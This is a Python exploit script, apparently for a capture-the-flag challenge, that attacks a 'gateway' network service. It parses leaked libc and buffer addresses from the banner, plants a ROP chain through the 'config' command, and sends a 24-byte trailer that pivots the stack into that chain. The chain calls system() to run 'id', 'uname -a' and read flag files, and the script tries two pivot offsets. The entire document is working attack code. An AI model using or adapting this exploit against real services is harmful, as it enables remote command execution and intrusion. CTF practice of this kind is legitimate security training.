import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_pivot(offset_name, trailer_func):
    host, port = get_target()
    print(f"\n==========================================")
    print(f"[*] Testing {offset_name} on {host}:{port}")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    
    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    ret = libc_base + 0x29139
    pop_rsp = libc_base + 0x35732
    cmd_addr = blob_addr + 0x100

    cmd = b"id; uname -a; cat flag* /flag* 2>&1\x00"

    # Build the Palace in operator_blob (512 bytes)
    # ROP chain inside operator_blob:
    rop = bytearray(512)
    chain = [
        ret,            # alignment
        pop_rdi,
        cmd_addr,
        system_addr,
        libc_base + 0x80e50, # puts in case system returns
        cmd_addr,
    ]
    chain_bytes = b"".join(p64(x) for x in chain)
    rop[0:len(chain_bytes)] = chain_bytes
    rop[0x100:0x100+len(cmd)] = cmd

    # 1. Upload Palace
    print("[*] Uploading Palace into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(rop))
    res_cfg = recv_until(s, b'gateway> ')
    print(f"[+] Config response: {res_cfg.decode('latin1', errors='replace')}")

    # 2. Ping
    print("[*] Triggering ping...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'hello_pipeline\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    # Build trailer
    trailer = trailer_func(pop_rsp, blob_addr)
    assert len(trailer) == 24
    s.sendall(trailer)

    # 3. Read result
    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"[+] Flushed: {flushed}")

    # Collect any output
    start = time.time()
    out = b""
    while time.time() - start < 3.0:
        try:
            s.settimeout(1.0)
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
            print(f"[!] RECEIVED: {chunk}")
        except socket.timeout:
            break
        except Exception as e:
            print(f"[-] Recv exc: {e}")
            break

    print(f"[+] Result ({offset_name}): {out}")
    s.close()
    return out

if __name__ == '__main__':
    # Candidate A: offset 0 is pop_rsp, offset 8 is blob_addr
    test_pivot("Candidate A (offset 0 = pop_rsp, offset 8 = blob)",
               lambda pop_rsp, blob: p64(pop_rsp) + p64(blob) + p64(0))

    # Candidate B: offset 8 is pop_rsp, offset 16 is blob_addr
    test_pivot("Candidate B (offset 8 = pop_rsp, offset 16 = blob)",
               lambda pop_rsp, blob: p64(0) + p64(pop_rsp) + p64(blob))
